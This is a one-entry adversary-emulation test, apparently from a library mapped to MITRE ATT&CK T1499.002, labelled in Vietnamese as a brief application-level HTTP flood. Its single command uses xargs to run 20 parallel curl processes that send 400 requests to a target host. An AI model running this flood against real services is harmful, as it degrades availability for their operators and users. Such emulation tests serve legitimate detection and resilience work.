# id: T1499.002-http-flood
# attack: T1499.002
# tactic: impact
# name: Dội 400 request HTTP trong vài giây (DoS mức ứng dụng, ngắn)
# executor: attacker
seq 400 | xargs -P 20 -I{} curl -s -o /dev/null "http://$TARGET/?n={}"
